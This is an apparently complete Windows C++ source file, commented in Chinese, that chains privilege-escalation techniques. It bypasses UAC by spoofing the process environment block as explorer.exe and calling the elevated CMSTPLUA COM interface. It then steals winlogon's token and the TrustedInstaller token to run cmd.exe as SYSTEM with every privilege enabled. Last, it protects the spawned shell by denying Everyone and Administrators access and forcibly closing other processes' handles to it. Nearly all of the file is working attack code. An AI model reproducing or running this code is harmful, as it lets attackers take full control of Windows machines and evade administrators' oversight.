#include <Windows.h>
#include <string>
#include <shlwapi.h>
#include <ShlObj_core.h>
#include <tlhelp32.h>
#include <ShObjIdl_core.h>
#include <Psapi.h>
#include <userenv.h>
#include <cstdlib>
#include <iostream>
#include <winternl.h>
#include <wchar.h>
#include <mmsystem.h>
#include <aclapi.h>
#include <sddl.h>
#include <vector>

#pragma comment(lib, "Shlwapi.lib")
#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "Userenv.lib")
using namespace std;

struct ICMLuaUtil { struct ICMLuaUtilVtbl* lpVtbl; };
typedef struct ICMLuaUtilVtbl {
	HRESULT(__stdcall* QueryInterface)(ICMLuaUtil*, IID&, void**);
	ULONG(__stdcall* AddRef)(ICMLuaUtil*);
	ULONG(__stdcall* Release)(ICMLuaUtil*);
	HRESULT(__stdcall* SetRasCredentials)(ICMLuaUtil*);
	HRESULT(__stdcall* SetRasEntryProperties)(ICMLuaUtil*);
	HRESULT(__stdcall* DeleteRasEntry)(ICMLuaUtil*);
	HRESULT(__stdcall* LaunchInfSection)(ICMLuaUtil*);
	HRESULT(__stdcall* LaunchInfSectionEx)(ICMLuaUtil*);
	HRESULT(__stdcall* CreateLayerDirectory)(ICMLuaUtil*);
	HRESULT(__stdcall* ShellExec)(ICMLuaUtil*, LPCTSTR, LPCTSTR, LPCTSTR, ULONG, ULONG);
} *PICMLuaUtilVtbl;

typedef struct _SYSTEM_HANDLE_TABLE_ENTRY_INFO {
	USHORT UniqueProcessId;
	USHORT CreatorBackTraceIndex;
	UCHAR ObjectTypeIndex;
	UCHAR HandleAttributes;
	USHORT HandleValue;
	PVOID Object;
	ULONG GrantedAccess;
} SYSTEM_HANDLE_TABLE_ENTRY_INFO, * PSYSTEM_HANDLE_TABLE_ENTRY_INFO;

typedef struct _SYSTEM_HANDLE_INFORMATION {
	ULONG NumberOfHandles;
	SYSTEM_HANDLE_TABLE_ENTRY_INFO Handles[1];
} SYSTEM_HANDLE_INFORMATION, * PSYSTEM_HANDLE_INFORMATION;

static int RevokeAllProcessHandlesToMe(DWORD pid = GetCurrentProcessId()) {
	// 1. 动态加载 NtQuerySystemInformation
	typedef NTSTATUS(NTAPI* pfnNtQuerySystemInformation)(SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);

	pfnNtQuerySystemInformation NtQuerySystemInformation = (pfnNtQuerySystemInformation)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation");

	if (!NtQuerySystemInformation) {
		return -1;
	}

	// 2. 动态获取当前进程的内核对象地址（用于和句柄指向的目标对象作比对）
	// 在 Win10/Win11 中，通常通过把当前进程句柄传给 NtQueryObject 或直接比对复制后的 ProcessID 判定

	// 3. 循环获取全系统的句柄表（由于句柄表随时在变，动态调整缓冲区大小）
	ULONG bufferSize = 0x100000; // 初始给 1MB
	std::vector<BYTE> buffer(bufferSize);
	NTSTATUS status;

	while (true) {
		ULONG returnLength = 0;
		status = NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)16, buffer.data(), bufferSize, &returnLength);
		if (status == 0x0C0000004 /* STATUS_INFO_LENGTH_MISMATCH */) {
			bufferSize = returnLength + 0x10000; // 留出富余量
			buffer.resize(bufferSize);
			continue;
		}
		break;
	}

	if (!NT_SUCCESS(status)) {
		return -1;
	}

	PSYSTEM_HANDLE_INFORMATION handleInfo = reinterpret_cast<PSYSTEM_HANDLE_INFORMATION>(buffer.data());
	HANDLE hCurrentProcess = GetCurrentProcess();
	int closedCount = 0;

	// 4. 遍历系统中的每一个句柄
	for (ULONG i = 0; i < handleInfo->NumberOfHandles; i++) {
		const auto& entry = handleInfo->Handles[i];

		// 排除自己持有的句柄
		if (entry.UniqueProcessId == pid) {
			continue;
		}

		// 打开持有该句柄的目标进程，需要 PROCESS_DUP_HANDLE 权限
		HANDLE hTargetProc = OpenProcess(PROCESS_DUP_HANDLE, FALSE, entry.UniqueProcessId);
		if (!hTargetProc) {
			continue;
		}

		HANDLE hDup = NULL;
		// 尝试将对方的句柄复制到本进程中，以便安全地检查它到底指向什么
		BOOL duplicated = DuplicateHandle(
			hTargetProc,
			(HANDLE)(ULONG_PTR)entry.HandleValue,
			hCurrentProcess,
			&hDup,
			0,
			FALSE,
			DUPLICATE_SAME_ACCESS
		);

		if (duplicated && hDup) {
			// 检查这个句柄是否是一个“进程句柄”，并且其指向的目标进程 ID 就是我们自己
			if (GetProcessId(hDup) == pid) {
				CloseHandle(hDup); // 先关闭本地复制出来的临时句柄

				// 5. 核心：通过设置 DUPLICATE_CLOSE_SOURCE 强行关闭目标进程中的原始句柄
				HANDLE hDummy = NULL;
				BOOL revoked = DuplicateHandle(
					hTargetProc,
					(HANDLE)(ULONG_PTR)entry.HandleValue,
					hCurrentProcess,
					&hDummy,
					0,
					FALSE,
					DUPLICATE_CLOSE_SOURCE // 强行销毁源句柄！
				);

				if (revoked) {
					CloseHandle(hDummy); // 关闭本次复制产生的虚拟句柄
					closedCount++;
				}
			}
			else {
				CloseHandle(hDup);
			}
		}

		CloseHandle(hTargetProc);
	}

	return closedCount;
}

static BOOL SetProcessAccess(HANDLE hProcess = GetCurrentProcess()) {
	PACL pOldDACL = NULL, pNewDACL = NULL;
	PSECURITY_DESCRIPTOR pSD = NULL;
	EXPLICIT_ACCESS_W ea[2] = { 0 };
	if (GetSecurityInfo(hProcess, SE_KERNEL_OBJECT, DACL_SECURITY_INFORMATION, NULL, NULL, &pOldDACL, NULL, &pSD) != ERROR_SUCCESS)
		return FALSE;
	PSID pEveryoneSid = NULL;
	PSID pAdminSid = NULL;
	ConvertStringSidToSidA("S-1-1-0", &pEveryoneSid);
	ConvertStringSidToSidA("S-1-5-32-544", &pAdminSid);
	ea[0].grfAccessPermissions = PROCESS_ALL_ACCESS;
	ea[0].grfAccessMode = DENY_ACCESS;
	ea[0].grfInheritance = NO_INHERITANCE;
	ea[0].Trustee.TrusteeForm = TRUSTEE_IS_SID;
	ea[0].Trustee.TrusteeType = TRUSTEE_IS_WELL_KNOWN_GROUP;
	ea[0].Trustee.ptstrName = (LPWSTR)pEveryoneSid;
	ea[1].grfAccessPermissions = PROCESS_ALL_ACCESS;
	ea[1].grfAccessMode = DENY_ACCESS;
	ea[1].grfInheritance = NO_INHERITANCE;
	ea[1].Trustee.TrusteeForm = TRUSTEE_IS_SID;
	ea[1].Trustee.TrusteeType = TRUSTEE_IS_WELL_KNOWN_GROUP;
	ea[1].Trustee.ptstrName = (LPWSTR)pAdminSid;
	DWORD result = ERROR_FUNCTION_FAILED;
	if (SetEntriesInAclW(2, ea, pOldDACL, &pNewDACL) != ERROR_SUCCESS)
		goto cleanup;
	result = SetSecurityInfo(hProcess, SE_KERNEL_OBJECT, DACL_SECURITY_INFORMATION | PROTECTED_DACL_SECURITY_INFORMATION, NULL, NULL, pNewDACL, NULL);
cleanup:
	if (pSD) LocalFree(pSD);
	if (pNewDACL) LocalFree(pNewDACL);
	if (pEveryoneSid) LocalFree(pEveryoneSid);
	if (pAdminSid) LocalFree(pAdminSid);
	return (result == ERROR_SUCCESS);
}

static BOOL RunProgramInCurrentConsole(const wstring& _Command) {
	SECURITY_ATTRIBUTES sa{};
	sa.nLength = sizeof(SECURITY_ATTRIBUTES);
	sa.bInheritHandle = true;
	sa.lpSecurityDescriptor = 0;
	HANDLE hStdOutRead, hStdOutWrite, hStdErrRead, hStdErrWrite;
	CreatePipe(&hStdOutRead, &hStdOutWrite, &sa, 0);
	CreatePipe(&hStdErrRead, &hStdErrWrite, &sa, 0);
	SetHandleInformation(hStdOutRead, HANDLE_FLAG_INHERIT, 0);
	SetHandleInformation(hStdErrRead, HANDLE_FLAG_INHERIT, 0);
	STARTUPINFOW si{};
	PROCESS_INFORMATION pi{};
	si.cb = sizeof(STARTUPINFOW);
	si.dwFlags = STARTF_USESTDHANDLES;
	si.hStdInput = GetStdHandle(STD_INPUT_HANDLE);
	si.hStdOutput = hStdOutWrite;
	si.hStdError = hStdOutWrite;
	BOOL bCreateSuccess = CreateProcessW(0, LPWSTR(_Command.c_str()), 0, 0, true, CREATE_NEW_CONSOLE, 0, 0, &si, &pi);
	CloseHandle(hStdOutWrite);
	CloseHandle(hStdErrWrite);
	char buffer[4096]{};
	DWORD dw = 0;
	while (ReadFile(hStdOutRead, buffer, sizeof(buffer) - 1, &dw, 0) && dw > 0) {
		buffer[dw] = '\0';
		WriteConsoleA(GetStdHandle(STD_OUTPUT_HANDLE), buffer, dw, 0, 0);
	}
	WaitForSingleObject(pi.hProcess, INFINITE);
	GetExitCodeProcess(pi.hProcess, &dw);
	CloseHandle(pi.hProcess);
	CloseHandle(pi.hThread);
	CloseHandle(hStdOutRead);
	CloseHandle(hStdErrRead);
	return dw;
}

static DWORD RunProgramSilent(const wstring& cmd) {
	STARTUPINFOW si{};
	si.cb = sizeof(STARTUPINFOW);
	si.dwFlags = STARTF_USESTDHANDLES;
	si.hStdInput = GetStdHandle(STD_INPUT_HANDLE);
	si.hStdOutput = GetStdHandle(STD_OUTPUT_HANDLE);
	si.hStdError = GetStdHandle(STD_ERROR_HANDLE);
	PROCESS_INFORMATION pi{};
	if (!CreateProcessW(0, LPWSTR(cmd.c_str()), 0, 0, TRUE, CREATE_NO_WINDOW, 0, 0, &si, &pi))
		return GetLastError();
	WaitForSingleObject(pi.hProcess, INFINITE);
	DWORD exitCode;
	GetExitCodeProcess(pi.hProcess, &exitCode);
	CloseHandle(pi.hProcess);
	CloseHandle(pi.hThread);
	return exitCode;
}

static int entry(int argc, wchar_t* argv[]) {
	if (argc > 1) {
		wstring cmd = L"cmd.exe /c ";
		for (int i = 1; i < argc; ++i) {
			if (i > 1)
				cmd += L" ";
			cmd += wstring(L"\"") + argv[i] + L"\"";
		}
		return RunProgramSilent(cmd);
	}
	HANDLE hToken = NULL, hDupToken = NULL;
	if (OpenProcessToken(GetCurrentProcess(), TOKEN_ALL_ACCESS, &hToken)) {
		DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &hDupToken);
		CloseHandle(hToken);
	}
	STARTUPINFOW si{};
	si.cb = sizeof(STARTUPINFOW);
	si.dwFlags = STARTF_USESHOWWINDOW;
	si.wShowWindow = SW_SHOW;
	si.lpDesktop = LPWSTR(L"WinSta0\\Default");
	PROCESS_INFORMATION pi{};
	BOOL created = FALSE;
	wchar_t systemDir[MAX_PATH]{};
	GetSystemDirectoryW(systemDir, MAX_PATH);
	wstring cmdPath = wstring(systemDir) + L"\\cmd.exe";
	wstring cmdLine = L"\"" + cmdPath + L"\" /k";
	if (hDupToken) {
		DWORD sessionId = WTSGetActiveConsoleSessionId();
		if (sessionId != 0xFFFFFFFF && SetTokenInformation(hDupToken, TokenSessionId, &sessionId, sizeof(sessionId))) {
			LPVOID env = NULL;
			CreateEnvironmentBlock(&env, hDupToken, FALSE);
			created = CreateProcessAsUserW(hDupToken, 0, LPWSTR(cmdLine.data()), NULL, NULL, FALSE, CREATE_NEW_CONSOLE | CREATE_UNICODE_ENVIRONMENT, env, NULL, &si, &pi);
			if (env)
				DestroyEnvironmentBlock(env);
		}
		CloseHandle(hDupToken);
	}
	if (!created) {
		created = CreateProcessW(0, LPWSTR(cmdLine.data()), 0, 0, FALSE, CREATE_NEW_CONSOLE, 0, NULL, &si, &pi);
	}
	if (!created) {
		return GetLastError();
	}
	SetProcessAccess(pi.hProcess);
	//WaitForSingleObject(pi.hProcess, INFINITE);
	CloseHandle(pi.hProcess);
	CloseHandle(pi.hThread);
	MessageBoxA(0, to_string(RevokeAllProcessHandlesToMe(pi.dwProcessId)).c_str(), "hello", 0);
	return 0;
}

int main(int argc = 0, char* argv[] = { 0 }) {
	wchar_t szPath[MAX_PATH]{}, chExplorer[MAX_PATH];
	GetModuleFileNameW(0, szPath, MAX_PATH);
	if (!GetWindowsDirectoryW(chExplorer, MAX_PATH))
		return 0;
	HANDLE hToken{}, hSnapshot{}, hTokenSystem{}, hTokenWinlogon{}, hTokenUIAccess{};
	TOKEN_ELEVATION tokenElevation{};
	DWORD dw;
	OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken);
	GetTokenInformation(hToken, TokenElevation, &tokenElevation, sizeof(tokenElevation), &dw);
	// 如果进程已提升（管理员权限）
	if (tokenElevation.TokenIsElevated) { // PART 2: SYSTEM
		DWORD isSystem = 0, sid_ = 0, sid = 0;
		CloseHandle(hToken);
		PTOKEN_USER pToken{};
		OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken);
		GetTokenInformation(hToken, TokenUser, NULL, 0, &dw);
		pToken = (PTOKEN_USER)LocalAlloc(LPTR, dw);
		GetTokenInformation(hToken, TokenUser, pToken, dw, &dw);
		BYTE systemSid[SECURITY_MAX_SID_SIZE]{};
		dw = sizeof(systemSid);
		if (CreateWellKnownSid(WinLocalSystemSid, NULL, systemSid, &dw)) {
			if (EqualSid(pToken->User.Sid, systemSid)) {
				isSystem = true;
			}
		}
		LocalFree(pToken);
		CloseHandle(hToken);
		if (!isSystem) {
			hSnapshot = CreateToolhelp32Snapshot(2, 0);
			DWORD pid = 0;
			PROCESSENTRY32W pe = { sizeof(PROCESSENTRY32W) };
			SECURITY_ATTRIBUTES tAttr{};
			STARTUPINFOW si{};
			si.wShowWindow = SW_HIDE;
			PROCESS_INFORMATION pi{};
			si.lpDesktop = LPWSTR(L"WinSta0\\Default");
			if (Process32FirstW(hSnapshot, &pe)) {
				do {
					if (wcscmp(pe.szExeFile, L"winlogon.exe") == 0) {
						pid = pe.th32ProcessID;
						break;
					}
				} while (Process32NextW(hSnapshot, &pe));
			}
			HANDLE hDupToken{};
			OpenProcessToken(OpenProcess(4096, 0, pid), 2, &hToken);
			DuplicateTokenEx(hToken, 983551, &tAttr, SecurityImpersonation, TokenImpersonation, &hDupToken);
			LUID luid{};
			SERVICE_STATUS_PROCESS bStatus{};
			if (!ImpersonateLoggedOnUser(hDupToken))
				return 0;
			SC_HANDLE hSCManager = OpenSCManagerW(0, SERVICES_ACTIVE_DATABASEW, 1), hService = OpenServiceW(hSCManager, L"TrustedInstaller", 20);
			while (QueryServiceStatusEx(hService, SC_STATUS_PROCESS_INFO, LPBYTE(&bStatus), sizeof(bStatus), &dw)) {
				if (bStatus.dwCurrentState == 1) {
					StartServiceW(hService, 0, 0);
				}
				else if (bStatus.dwCurrentState == 4) {
					OpenProcessToken(OpenProcess(4096, 0, bStatus.dwProcessId), 2, &hToken);
					DuplicateTokenEx(hToken, 983551, &tAttr, SecurityImpersonation, TokenImpersonation, &hDupToken);
					wstring commandLine = wstring() + L"/c " + szPath;
					for (int i = 1; i < argc; ++i) {
						// 将每个参数从 UTF-8 转换为宽字符，并添加引号以支持路径中包含空格
						int len = MultiByteToWideChar(CP_UTF8, 0, argv[i], -1, 0, 0);
						wchar_t* arg = new wchar_t[len];
						MultiByteToWideChar(CP_UTF8, 0, argv[i], -1, arg, len);
						commandLine += L" \"" + wstring(arg) + L"\"";
					}
					return CreateProcessWithTokenW(hDupToken, 1, (chExplorer + wstring(L"\\System32\\cmd.exe")).c_str(), LPWSTR(commandLine.c_str()), CREATE_NO_WINDOW /*CREATE_NEW_CONSOLE*/, 0, 0, &si, &pi);
				}
			}
			return -1;
		}
		else { // PART 3: EXECUTE - 已是 SYSTEM，提升所有可用权限并运行 cmd
			// 获取并启用当前进程的所有权限
			DWORD size;
			PTOKEN_PRIVILEGES privileges{};
			OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken);
			GetTokenInformation(hToken, TokenPrivileges, 0, 0, &size);
			privileges = (PTOKEN_PRIVILEGES)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT, size);
			GetTokenInformation(hToken, TokenPrivileges, privileges, size, &size);
			for (int i = 0; i < (int)privileges->PrivilegeCount; i++) {
				privileges->Privileges[i].Attributes = SE_PRIVILEGE_ENABLED;
				wchar_t pname[MAX_PATH]{};
				LookupPrivilegeNameW(0, &privileges->Privileges[i].Luid, pname, &dw);
			}
			AdjustTokenPrivileges(hToken, false, privileges, 0, 0, 0);
			if (privileges) LocalFree(privileges);
			if (hToken) CloseHandle(hToken);
			wstring fullPath(szPath);
			size_t pos = fullPath.find_last_of(L"\\");
			if (pos != -1) {
				wstring directory = fullPath.substr(0, pos);
				SetCurrentDirectoryW(directory.c_str());
			}
			// 分离参数并调用 entry 函数执行命令
			int argc = 0;
			wchar_t** argv = CommandLineToArgvW(GetCommandLineW(), &argc);
			SetConsoleTitleW(GetCommandLineW());
			return entry(argc, argv);
		}
	}
	else { // PART 1: BYPASS_UAC
		//使用 https://github.com/0xlane/BypassUAC 的方法
		typedef struct _RTL_OSVERSIONINFOEXW {
			ULONG dwOSVersionInfoSize, dwMajorVersion, dwMinorVersion, dwBuildNumber, dwPlatformId;
			WCHAR szCSDVersion[128];
			USHORT wServicePackMajor, wServicePackMinor, wSuiteMask;
			BYTE wProductType, wReserved;
		} RTL_OSVERSIONINFOEXW, * PRTL_OSVERSIONINFOEXW;
		typedef NTSTATUS(WINAPI* PRtlGetVersion)(PRTL_OSVERSIONINFOEXW);
		HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
		PRtlGetVersion RtlGetVersion = (PRtlGetVersion)GetProcAddress(ntdll, "RtlGetVersion");
		RTL_OSVERSIONINFOEXW osvi = { sizeof(RTL_OSVERSIONINFOEXW) };
		RtlGetVersion(&osvi);
		wchar_t root[MAX_PATH]{}, full[MAX_PATH]{}, pwExplorer[MAX_PATH]{};
		GetFullPathNameW(szPath, MAX_PATH, full, 0);
		PathStripToRootW(full);
		wcscpy_s(root, full);
		typedef struct _UNICODE_STRING {
			USHORT Length;
			USHORT MaximumLength;
			PWSTR  Buffer;
		} UNICODE_STRING, * PUNICODE_STRING;
		typedef NTSTATUS(NTAPI* pNtQueryInformationProcess)(HANDLE ProcessHandle, DWORD ProcessInformationClass, PVOID ProcessInformation, DWORD ProcessInformationLength, PDWORD ReturnLength);
		typedef NTSTATUS(NTAPI* pRtlEnterCriticalSection)(PRTL_CRITICAL_SECTION CriticalSection);
		typedef NTSTATUS(NTAPI* pRtlLeaveCriticalSection)(PRTL_CRITICAL_SECTION CriticalSection);
		typedef void (WINAPI* pRtlInitUnicodeString)(PUNICODE_STRING DestinationString, PCWSTR SourceString);
		typedef struct _LIST_ENTRY {
			struct _LIST_ENTRY* Flink;
			struct _LIST_ENTRY* Blink;
		} LIST_ENTRY, * PLIST_ENTRY;
		typedef struct _PROCESS_BASIC_INFORMATION
		{
			LONG ExitStatus;
			PVOID PebBaseAddress;
			ULONG_PTR AffinityMask;
			LONG BasePriority;
			ULONG_PTR UniqueProcessId;
			ULONG_PTR ParentProcessId;
		} PROCESS_BASIC_INFORMATION, * PPROCESS_BASIC_INFORMATION;
		typedef struct _PEB_LDR_DATA {
			ULONG Length;
			BOOLEAN Initialized;
			HANDLE SsHandle;
			LIST_ENTRY InLoadOrderModuleList;
			LIST_ENTRY InMemoryOrderModuleList;
			LIST_ENTRY InInitializationOrderModuleList;
			PVOID EntryInProgress;
			BOOLEAN ShutdownInProgress;
			HANDLE ShutdownThreadId;
		} PEB_LDR_DATA, * PPEB_LDR_DATA;
		typedef struct _RTL_USER_PROCESS_PARAMETERS {
			BYTE  Reserved1[16];
			PVOID Reserved2[10];
			UNICODE_STRING ImagePathName;
			UNICODE_STRING CommandLine;
		} RTL_USER_PROCESS_PARAMETERS, * PRTL_USER_PROCESS_PARAMETERS;
		typedef struct _PEB {
			BOOLEAN InheritedAddressSpace;
			BOOLEAN ReadImageFileExecOptions;
			BOOLEAN BeingDebugged;
			union {
				BOOLEAN BitField;
				struct {
					BOOLEAN ImageUsesLargePages : 1;
					BOOLEAN IsProtectedProcess : 1;
					BOOLEAN IsLegacyProcess : 1;
					BOOLEAN IsImageDynamicallyRelocated : 1;
					BOOLEAN SkipPatchingUser32Forwarders : 1;
					BOOLEAN SpareBits : 3;
				};
			};
			HANDLE Mutant;
			PVOID ImageBaseAddress;
			PPEB_LDR_DATA Ldr;
			PRTL_USER_PROCESS_PARAMETERS ProcessParameters;
			PVOID SubSystemData, ProcessHeap;
			PRTL_CRITICAL_SECTION FastPebLock;
		} PEB, * PPEB;
		typedef struct _LDR_DATA_TABLE_ENTRY {
			LIST_ENTRY InLoadOrderLinks;
			LIST_ENTRY InMemoryOrderLinks;
			union {
				LIST_ENTRY InInitializationOrderLinks;
				LIST_ENTRY InProgressLinks;
			};
			PVOID DllBase, EntryPoint;
			ULONG SizeOfImage, Flags;
			UNICODE_STRING FullDllName, BaseDllName;
			WORD LoadCount, TlsIndex;
			union {
				LIST_ENTRY HashLinks;
				struct {
					PVOID SectionPointer;
					ULONG CheckSum;
				};
			};
			union {
				ULONG TimeDateStamp;
				PVOID LoadedImports;
			};
		} LDR_DATA_TABLE_ENTRY, * PLDR_DATA_TABLE_ENTRY;
		PROCESS_BASIC_INFORMATION pbi{};
		PPEB peb{};
		PPEB_LDR_DATA pld{};
		PLDR_DATA_TABLE_ENTRY ldte{};
		pNtQueryInformationProcess NtQueryInformationProcess = (pNtQueryInformationProcess)GetProcAddress(ntdll, "NtQueryInformationProcess");
		pRtlEnterCriticalSection RtlEnterCriticalSection = (pRtlEnterCriticalSection)GetProcAddress(ntdll, "RtlEnterCriticalSection");
		pRtlLeaveCriticalSection RtlLeaveCriticalSection = (pRtlLeaveCriticalSection)GetProcAddress(ntdll, "RtlLeaveCriticalSection");
		pRtlInitUnicodeString RtlInitUnicodeString = (pRtlInitUnicodeString)GetProcAddress(ntdll, "RtlInitUnicodeString");
		HANDLE hProcess = (HANDLE)-1;
		NtQueryInformationProcess(hProcess, 0, &pbi, sizeof(pbi), 0);
		ReadProcessMemory(hProcess, &pbi.PebBaseAddress, &peb, sizeof(peb), 0);
		ReadProcessMemory(hProcess, &peb->Ldr, &pld, sizeof(pld), 0);
		wcscat_s(chExplorer, sizeof(chExplorer) / sizeof(wchar_t), L"\\explorer.exe");
		wcscpy_s(pwExplorer, MAX_PATH, chExplorer);
		RtlEnterCriticalSection(peb->FastPebLock);
		RtlInitUnicodeString(&peb->ProcessParameters->ImagePathName, pwExplorer);
		RtlInitUnicodeString(&peb->ProcessParameters->CommandLine, pwExplorer);
		wchar_t wFullDllName[MAX_PATH]{};
		LPVOID pStartModuleInfo = peb->Ldr->InLoadOrderModuleList.Flink;
		LPVOID pNextModuleInfo = pld->InLoadOrderModuleList.Flink;
		do {
			ReadProcessMemory(hProcess, &pNextModuleInfo, &ldte, sizeof(ldte), 0);
			ReadProcessMemory(hProcess, (LPVOID)ldte->FullDllName.Buffer, (LPVOID)&wFullDllName, ldte->FullDllName.MaximumLength, 0);
			if (_wcsicmp(szPath, wFullDllName) == 0) {
				RtlInitUnicodeString(&ldte->FullDllName, pwExplorer);
				RtlInitUnicodeString(&ldte->BaseDllName, pwExplorer);
				break;
			}
			pNextModuleInfo = ldte->InLoadOrderLinks.Flink;
		} while (pNextModuleInfo != pStartModuleInfo);
		RtlLeaveCriticalSection(peb->FastPebLock);
		ICMLuaUtil* CMLuaUtil{};
		void* ElevatedObject{};
		HRESULT rs = CoInitializeEx(0, COINIT_APARTMENTTHREADED);
		wchar_t szMoniker[MAX_PATH]{};
		BIND_OPTS3 bop = { sizeof(bop) };
		bop.dwClassContext = CLSCTX_LOCAL_SERVER;
		wcscpy_s(szMoniker, L"Elevation:Administrator!new:");
		wcscat_s(szMoniker, L"{3E5FC7F9-9A51-4367-9063-A120244FBEC7}");
		IID iidCMLua;
		rs = IIDFromString(L"{6EDD6D74-C007-4E75-B76A-E5740995E24C}", &iidCMLua);
		HRESULT hrGet = CoGetObject(szMoniker, (BIND_OPTS*)&bop, iidCMLua, &ElevatedObject);
		CMLuaUtil = (ICMLuaUtil*)ElevatedObject;
		PathRemoveFileSpecW(chExplorer);
		wstring commandLine = wstring() + L"/c " + szPath;
		for (int i = 1; i < argc; ++i) {
			int len = MultiByteToWideChar(CP_UTF8, 0, argv[i], -1, 0, 0);
			wchar_t* arg = new wchar_t[len];
			MultiByteToWideChar(CP_UTF8, 0, argv[i], -1, arg, len);
			commandLine += L" \"" + wstring(arg) + L"\"";
		}
		CMLuaUtil->lpVtbl->ShellExec(CMLuaUtil, (chExplorer + wstring(L"\\System32\\cmd.exe")).c_str(), commandLine.c_str(), 0, 0, SW_HIDE);
		return GetLastError();
	}
}

int WinMain(_In_ HINSTANCE hInstance, _In_opt_ HINSTANCE hPrevInstance, _In_ LPSTR lpCmdLine, _In_ int nShowCmd) {
	int argc = 0;
	wchar_t** argv = CommandLineToArgvW(GetCommandLineW(), &argc);
	return entry(argc, argv);
}
